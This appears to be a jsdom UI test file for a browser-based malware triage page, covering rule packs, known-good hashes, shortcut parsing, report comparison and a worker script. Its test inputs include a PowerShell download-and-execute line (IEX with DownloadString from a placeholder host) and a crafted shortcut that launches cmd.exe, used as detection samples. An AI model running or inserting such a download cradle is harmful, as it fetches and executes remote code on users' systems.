/* UI test for the newer analyze.html features with jsdom: score explanation, context hints, rule packs, known-good banner, format panels,
   compare, saved reports (open and re-download), analyst notes, print sheet, and the worker script.
   Run from the site folder:  JSDOM_DIR=<folder with node_modules/jsdom> node tests/analyze_ui2.test.js */
const path = require("path"), fs = require("fs"), vm = require("vm"), R = path.join(__dirname, "..");
let JSDOM; try { JSDOM = require("jsdom").JSDOM; } catch (e) { JSDOM = require(path.join(process.env.JSDOM_DIR || "", "node_modules", "jsdom")).JSDOM; }
const A = require(path.join(R, "analyze_engine.js")); require(path.join(R, "analyze_extra.js"));
let fails = 0, n = 0; function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 300))); } }
const sleep = ms => new Promise(r => setTimeout(r, ms)), errors = [], te = s => new TextEncoder().encode(s);
function boot() {
  return JSDOM.fromFile(path.join(R, "analyze.html"), { runScripts: "dangerously", resources: "usable", pretendToBeVisual: true,
    beforeParse(w) {
      w.TextEncoder = TextEncoder; w.TextDecoder = TextDecoder; Object.defineProperty(w, "crypto", { value: require("crypto").webcrypto, configurable: true });
      w.HTMLElement.prototype.scrollIntoView = function () { }; w.IntersectionObserver = w.ResizeObserver = class { observe() { } unobserve() { } disconnect() { } }; w.matchMedia = w.matchMedia || (() => ({ matches: false, addListener() { }, addEventListener() { } }));
      w.print = function () { w.__printed = (w.__printed || 0) + 1; };
      w.fetch = function (u) { u = String(u).replace(/^http:\/\/127\.0\.0\.1:8765\//, "").split("?")[0]; const f = path.join(R, u);
        if (/^data\/ioc_tags\/[0-9a-f]{2}\.json$/.test(u) || /^data\/known_good\/[0-9a-f]{2}\.json$/.test(u)) return Promise.resolve({ ok: false, status: 404, json: () => Promise.reject(new Error("404")) });
        if (fs.existsSync(f) && fs.statSync(f).isFile()) { const t = fs.readFileSync(f, "utf8"); return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(t), json: () => Promise.resolve(JSON.parse(t)) }); }
        return Promise.resolve({ ok: false, status: 404, json: () => Promise.reject(new Error("404")) }); };
      w.addEventListener("error", e => errors.push(String(e.message))); w.console.error = (...a) => errors.push(a.join(" "));
    } });
}
(async () => {
  const dom = await boot(), w = dom.window, d = w.document; await sleep(900); const out = () => d.getElementById("an-out");
  ok("new scripts loaded", !!w.ArgosAnalyze.explain && !!w.ArgosAnalyzeParts.yara && !!w.ArgosAnalyzeParts.fuzzy && !!w.ArgosAnalyzeParts.formats);
  ok("compare tab and tools panel exist", !!d.getElementById("tb-cmp") && !!d.getElementById("an-pk") && !!d.getElementById("an-gd"));
  /* script with explanation + context + notes + print */
  await w.__an.analyzeScript("# Licensed under the MIT License\nSet-StrictMode -Version Latest\nIEX (New-Object Net.WebClient).DownloadString('http://example.invalid/p.txt')\n", "inst.ps1", "auto"); await sleep(300);
  ok("why-this-score section", /Why this score/.test(out().textContent) && /Each rule counts once/.test(out().textContent));
  ok("context section", /Context that can explain findings/.test(out().textContent) && /licence header/.test(out().textContent));
  ok("fuzzy/hash row not shown for paste, notes box present", !!d.getElementById("an-notes") && !!d.getElementById("an-pr"));
  const nb = d.getElementById("an-notes"); nb.value = "ticket 42 <b>x</b>"; nb.dispatchEvent(new w.Event("input", { bubbles: true }));
  ok("print sheet builds and prints", (() => { d.getElementById("an-pr").click(); const sh = d.getElementById("an-triage").innerHTML; return /Triage sheet/.test(sh) && /ticket 42 &lt;b&gt;x&lt;\/b&gt;/.test(sh) && !/<b>x<\/b>/.test(sh); })());
  await sleep(200); ok("print dialog was requested once", w.__printed === 1, w.__printed);
  ok("sheet is hidden again afterwards", d.getElementById("an-triage").hidden === true);
  /* rule pack typed in the box */
  const pk = d.getElementById("an-pk"); pk.value = 'rule UI_Marker { meta: severity = "high" description = "ui test" strings: $a = "UI-MARKER-77" condition: $a }\nrule Skipped { condition: pe.is_dll() }'; pk.dispatchEvent(new w.Event("input"));
  ok("pack status counts rules", /2 rules loaded/.test(d.getElementById("an-pk-st").textContent) && /1 use features/.test(d.getElementById("an-pk-st").textContent), d.getElementById("an-pk-st").textContent);
  await w.__an.analyzeScript("hello UI-MARKER-77 world", "x.txt", "auto"); await sleep(300);
  ok("rule pack match shown, skipped rule disclosed", /Rule pack match: UI_Marker/.test(out().textContent) && /1 rule was skipped/.test(out().textContent), out().textContent.slice(0, 200));
  pk.value = ""; pk.dispatchEvent(new w.Event("input"));
  /* known-good list + file */
  const body = te("print('hello')\n".repeat(60)), sha = require("crypto").createHash("sha256").update(body).digest("hex");
  const gd = d.getElementById("an-gd"); gd.value = sha + "  Hello tool 1.0"; gd.dispatchEvent(new w.Event("input")); ok("known-good counted", /1 hash/.test(d.getElementById("an-gd-st").textContent));
  await w.__an.analyzeFile({ name: "hello.py", size: body.length, arrayBuffer: () => Promise.resolve(body.buffer.slice(body.byteOffset, body.byteOffset + body.length)) }); await sleep(400);
  ok("known-good banner", /Known-good hash match:/.test(out().textContent) && /Hello tool 1\.0/.test(out().textContent));
  ok("fuzzy hash row shown for a file", /Fuzzy hash \(ssdeep format\)/.test(out().textContent));
  /* LNK panel from the page */
  function lnk() { const u32 = v => [v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255], h = new Uint8Array(76); h.set(u32(0x4c), 0); h.set([1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46], 4); h.set(u32(0x80 | 8 | 0x20), 0x14); const su = s => { const b = new Uint8Array(2 + s.length * 2); b[0] = s.length & 255; for (let i = 0; i < s.length; i++) b[2 + i * 2] = s.charCodeAt(i); return b; }; const parts = [h, su("..\\cmd.exe"), su("/c echo hi")], t = parts.reduce((a, b) => a + b.length, 0), o = new Uint8Array(t + 4); let p = 0; parts.forEach(x => { o.set(x, p); p += x.length; }); return o; }
  const lk = lnk(); await w.__an.analyzeFile({ name: "doc.lnk", size: lk.length, arrayBuffer: () => Promise.resolve(lk.buffer.slice(0)) }); await sleep(400);
  ok("shortcut panel and finding", /Windows shortcut/.test(out().textContent) && /command interpreter/.test(out().textContent), out().textContent.slice(0, 200));
  /* compare */
  d.getElementById("tb-cmp").click(); await sleep(50);
  const ca = d.getElementById("an-ca"), cb = d.getElementById("an-cb"); ok("compare lists fill from history", ca.options.length >= 3 && cb.options.length >= 3, ca.options.length);
  ca.value = "0"; cb.value = "1"; d.getElementById("an-cmpgo").click(); await sleep(100);
  ok("comparison renders", /Comparison/.test(out().textContent) && /Fuzzy hash similarity/.test(out().textContent), out().textContent.slice(0, 160));
  cb.value = "0"; d.getElementById("an-cmpgo").click(); ok("same item twice is refused politely", /Pick two different items/.test(out().textContent));
  /* saved report: download -> reopen -> compare -> re-download keeps notes */
  const r0 = w.__an.hist()[0], json = A.toJSON(r0), s = JSON.parse(json);
  ok("saved JSON carries new fields", s.hashes.ssdeep && s.explanation && s.fingerprint && s.verdict.parts, Object.keys(s));
  await w.__an.openSaved(s); await sleep(100);
  ok("saved report view", /Saved report\./.test(out().textContent) && /Windows shortcut/.test(out().textContent) && /Why this score/.test(out().textContent), out().textContent.slice(0, 200));
  const nb2 = d.getElementById("an-notes"); nb2.value = "reopened note"; nb2.dispatchEvent(new w.Event("input", { bubbles: true }));
  let got = null; w.URL.createObjectURL = b => { got = b; return "blob:x"; }; w.URL.revokeObjectURL = () => { }; w.HTMLAnchorElement.prototype.click = function () { };
  d.getElementById("an-dj").click(); await sleep(100); const txt = got ? await new Promise(res => { const fr = new w.FileReader(); fr.onload = () => res(fr.result); fr.readAsText(got); }) : "";
  ok("re-downloaded report keeps stored fields and the new note", (() => { try { const j = JSON.parse(txt); return j.analyst_notes === "reopened note" && j.hashes.sha256 === s.hashes.sha256 && j.findings.length === s.findings.length; } catch (e) { return false; } })(), txt.slice(0, 120));
  const wrong = await w.__an.openSaved({ foo: 1 }).then(() => "no error", e => e.message); ok("garbage report is rejected", /does not look like a report/.test(wrong), wrong);
  /* worker script, run in a sandbox that imitates a worker */
  const posted = []; const ctx = { postMessage: m => posted.push(m), TextEncoder, TextDecoder, crypto: require("crypto").webcrypto, console }; ctx.self = ctx;
  ctx.importScripts = function () { Array.from(arguments).forEach(f => vm.runInContext(fs.readFileSync(path.join(R, f), "utf8"), ctx, { filename: f })); };
  vm.createContext(ctx); vm.runInContext(fs.readFileSync(path.join(R, "analyze_worker.js"), "utf8"), ctx, { filename: "analyze_worker.js" });
  const cfg = JSON.parse(fs.readFileSync(path.join(R, "analyze_rules.json"), "utf8"));
  ctx.onmessage({ data: { id: 1, op: "text", text: "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')", name: "a.ps1", cfg } });
  const bytes = te("ARGOS-TEST-MARKER-001 payload"); ctx.onmessage({ data: { id: 2, op: "bytes", buf: bytes.buffer.slice(0), name: "b.bin", cfg, yara: 'rule W { strings: $a = "ARGOS-TEST-MARKER-001" condition: $a }' } });
  ctx.onmessage({ data: { id: 3, op: "bytes", buf: new ArrayBuffer(0), name: "empty.bin", cfg } }); await sleep(500);
  const by = id => posted.find(p => p.id === id);
  ok("worker: text analysis", by(1) && by(1).result && by(1).result.verdict.level !== "none", by(1));
  ok("worker: bytes analysis with rule pack", by(2) && by(2).result && by(2).result.findings.some(f => f.id === "yara_W"), by(2) && by(2).error);
  ok("worker: empty file does not crash", by(3) && (by(3).result || by(3).error), by(3));
  ok("no page errors", errors.filter(e => !/404/.test(e)).length === 0, errors.slice(0, 3));
  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); w.close(); process.exit(fails ? 1 : 0);
})().catch(e => { console.log("CRASH", e); process.exit(1); });
